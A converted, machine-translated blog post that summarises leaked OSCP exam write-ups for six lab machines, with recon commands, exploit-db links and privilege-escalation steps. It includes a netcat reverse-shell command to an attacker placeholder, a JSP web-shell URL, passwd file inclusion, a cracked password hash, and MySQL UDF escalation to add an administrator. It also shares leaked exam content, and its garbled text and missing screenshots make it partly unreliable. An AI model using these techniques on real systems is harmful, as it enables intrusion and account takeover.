# OSCP Zhenti Leaked Currently Removed   InfoSec Learning.html

> Imported from `/tmp/opencode/htb_archives/oscp/OSCP Writeups/OSCP Zhenti Leaked-Currently Removed _ InfoSec Learning.html.pdf`
> Category: `misc`

## Page 1

InfoSec Learning



Home


Archive


label


search for
search for...
OSCP Zhenti leaked-currently removed
Published on 2019-12-03 | Classified in reference | Reading 522 times
OSCP Zhenti leaked-currently removed
Don't talk nonsense Safety trap March 15


0x0010-About:


The leak of this test question is because a foreign big brother is very unhappy about the large
number of substitutes and cheaters in the recent OSCP exam. In addition, the OSCP test
questions have changed for a long time, so this big guy is very angry, just in Some of the test
writeups have been published on Twitter and personal websites, and the official offsec
response has also been quick. The leaked machine has been removed from the test
environment. However, as learning is still worth learning, it helps to find out the routine.



Create PDF in your applications with the Pdfcrowd HTML to PDF API                                 PDFCROWD

## Page 2

The big brother's website is: https://cyb3rsick.com/
The real topic leaked is: https://cyb3rsick.com/category/oscp-exam-writups/?order=asc


0x0020-Explaining the old real topic:


0x0021-192.168.x.53 – offsecsmtp – OutOfBox


Original post portal: https://cyb3rsick.com/2019/01/20/192-168-x-53-offsecsmtp-outofbox-
machine-writeup/


Step 1: Information collection


Host scanning with nmap
Command: nmap 192.168.x.53 -A
Found port 80, and found that the 192.168.x.53 / robots.txt file leaked two md5 values (for
example: xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx), this is not for you to solve md5, this is the
directory that the person who deliberately hid.




Create PDF in your applications with the Pdfcrowd HTML to PDF API                             PDFCROWD

## Page 3

The second step: penetration


The file was found to contain vulnerabilities, and the GET request
"/xxxxxxxxxxxxxxxxxxxxxxxx/inc2.html?passwd" to obtain the passwd file:




Create PDF in your applications with the Pdfcrowd HTML to PDF API         PDFCROWD

## Page 4

Obtain a user name: OutOfBox
Use ssh to connect to the host, the account password is OutOfBox




Create PDF in your applications with the Pdfcrowd HTML to PDF API   PDFCROWD

## Page 5

Step 3: Elevation of authority


NSF is writable, you can create a working file, use setuid (0) to get root permissions:




After uploading, run to get root:




Create PDF in your applications with the Pdfcrowd HTML to PDF API                         PDFCROWD

## Page 6

[Routine Summary]:
1. The web service found in the port scan must be the focus;
2. If you have web, look at robots.txt first;
3. The user name in passwd must be a problem (weak password is likely);
4. One of the methods of privilege escalation: setuid (0)


0x0022-192.168.x.161 – Ph33r machine


Original post portal: https://cyb3rsick.com/2019/01/20/192-168-x-161-ph33r-machine-writeup/


Step 1: Information collection


Old rules nmap scan port: nmap -A 192.168.x.161




No valuable discovery, using onesixtyone scan, found that clam av is running on the host, this
software has known backdoor utilization
https://www.exploit-db.com/exploits/9913/



Create PDF in your applications with the Pdfcrowd HTML to PDF API                                PDFCROWD

## Page 7

The second step: penetration


Use the above exp to hit, you can get a bound shell on port 31337, nc is connected to root
permissions




[Routine Summary]:
1. The first step is nmap scanning;
2. When nmap finds no problem, try snmp scan, it may have strange effect;
3. Pay attention to the loopholes of some popular software, you can search on exploit-
db.


0x0023-192.168.x.55 – Admin-pc machine


Original post portal: https://cyb3rsick.com/2019/01/22/192-168-x-55-admin-pc-machine-
writeup/


Step 1: Information collection
nmap: nmap 192.168.x.55 -A
The results are as follows:




Create PDF in your applications with the Pdfcrowd HTML to PDF API                            PDFCROWD

## Page 8

Found ftp anonymous access.


The second step: penetration


Connect ftp to get the configuration file of xampp:




Create PDF in your applications with the Pdfcrowd HTML to PDF API   PDFCROWD

## Page 9

Obtain user authentication information as follows:
fm: $ apr1 $ yT3K79by $ RbmkKdKGdaXs80zPCIZnR1
The cracked text can be obtained as follows:
fm: x-files
Enter the background: 192.168.x.55: 10433 / admin can perform file management and execute
commands.
Upload nc and upload php file and execute the command "nc –vv YOUR_HOST 443 –e
cmd.exe" to get a rebound shell




Create PDF in your applications with the Pdfcrowd HTML to PDF API                           PDFCROWD

## Page 10

Step 3: Elevation of authority


Upload the web shell of jsp to the "c: / xampp / tomcat / webapps / examples" directory, and the
browser visits 192.168.x.55: 10433 / examples / cmd.jsp? Cmd = whoami to obtain the
administrator authority.


[Routine Summary]:
1. Anonymous ftp access, especially those with write permission must pay attention;
2. xampp is one of the important test sites, and attention should be paid to configuration
files and the like;
3. The high port is definitely suspicious, either the background or some software
vulnerabilities;
4. You can try different scripts for privilege escalation. It is very likely that the execution
permissions of different scripts are different. For example, php has low permissions and
jsp may have high permissions.


0x0024-192.168.x.53 – unreal tournament machine


Original post portal: https://cyb3rsick.com/2019/01/22/192-168-x-53-unreal-tournament-
machine-writeup/


Step 1: Information collection


Port scanning:


Create PDF in your applications with the Pdfcrowd HTML to PDF API                                  PDFCROWD

## Page 11

Tcp port is not found valuable, you can try udp port
It is found that udp opens port 7778, which is an IRC service. Use the IRC client to log in, and
find that the prompt message contains unreal tournament.


The second step: penetration


exploit-db searches for unreal tournament and finds the vulnerability exp: https://www.exploit-
db.com/exploits/16145
Replace the shellcode




Use msf to get it done.




Create PDF in your applications with the Pdfcrowd HTML to PDF API                                  PDFCROWD

## Page 12

[Routine Summary]:
1. Pay attention to the high port of udp;
2. Find popular software exp on exploit-db;
3. The ability to replace shellcode is a must.


0x0025-192.168.x.55 – UCAL Machine


Original post portal: https://cyb3rsick.com/2019/01/22/192-168-x-55-ucal-machine-writeup/


Step 1: Information collection


Web scan directly on "nikto -host 192.168.x.55"
Find:




The second step: penetration


Find exp on exploit-db:
https://www.exploit-db.com/raw/18775/
Hit it and get a rebound shell


Step 3: Elevation of authority



Create PDF in your applications with the Pdfcrowd HTML to PDF API                           PDFCROWD

## Page 13

Elevate rights using Mempodipper:
https://www.exploit-db.com/raw/35161/
Get it done


[Routine Summary]:
1. Web scanning mainly depends on which web program is used, and then find exp on
the exploit-db;
2. Elevate the rights and look at the kernel version to find exp.


0x0026-192.168.x.67 – OFFENSIV-W2K3 machine


Original post portal: https://cyb3rsick.com/2019/01/22/192-168-x-67-offensiv-w2k3-machine-
writeup/


Step 1: Information collection


http: //192.168.x.67: 8080 / mail / checkspool.php There is a remote command execution, you
can get a rebound shell


Step Two: Infiltrate and Elevate Rights


Read the configuration file C: \ Program Files \ hMailServer \ Bin \ hMailServer.INI
Get encrypted root password
Use C: \ Program Files \ hMailServer \ Addons \ Utilities \ DecryptBlowfish.vbs script to decrypt


Create PDF in your applications with the Pdfcrowd HTML to PDF API                                   PDFCROWD

## Page 14

Modify the configuration file and add the password as follows:
https://www.hmailserver.com/forum/viewtopic.php?t=31096


Upload lib_mysqludf_sys.dll to C: \ xampplite \ htdocs
Then upload the webshell file adminer.php
Execute command to call dll




Add an administrator account, login is the administrator.


[Routine Summary]:
1. The web is a common entry point for low-privilege shells;
2. The configuration file of the application software is the key (account password);
3, mysql udf elevation needs attention.



              More resources focus on the knowledge planet "OSCP is easy"




Create PDF in your applications with the Pdfcrowd HTML to PDF API                      PDFCROWD

## Page 15

# reference
oscp Zhenti analysis
Learning checklist: prepare for oscp
Article Directory
Site overview
  whale
whale
Aimed at Pro Penetration tester. Email
me "weaponmaster3070@gmail.com"

Create PDF in your applications with the Pdfcrowd HTML to PDF API   PDFCROWD

## Page 16

324   ⽇
25
35   标签
github
1 0x0010-About:
2 0x0020-Explanation of old real questions:
2.1 0x0021-192.168.x.53 – offsecsmtp –
OutOfBox
2.1.1 ⼀
2.1.2 ⼆
2.1.3 三       提
2.1.4 0x0022-192.168.x.161 – Ph33r
machine
2.1.5 ⼀
2.1.6 ⼆
2.1.7
2.1.8 0x0023-192.168.x.55 – Admin-pc
machine
2.1.9     ⼀
2.1.10
2.1.11 ⼆
2.1.12 三       提
2.1.13 0x0024-192.168.x.53 – unreal
tournament machine
2.1.14    ⼀
© 2020 whale

2.1.15    ⼆
By the Jekyll Powered
Theme- NexT.Mist
2.1.16

Create PDF in your applications with the Pdfcrowd HTML to PDF API   PDFCROWD

## Page 17

2.1.17 0x0025-192.168.x.55
Powered                      – UCAL
         number of visitors 4681 people Total visits 13425 times
Machine
   Google Translate
2.1.18    ⼀
 Original ⼆
2.1.19    text
2.1.20    三 a better
 Contribute    提 translation
2.1.21 0x0026-192.168.x.67 – OFFENSIV-
W2K3 machine
2.1.22 ⼀
2.1.23 ⼆           提
2.1.24




Create PDF in your applications with the Pdfcrowd HTML to PDF API   PDFCROWD
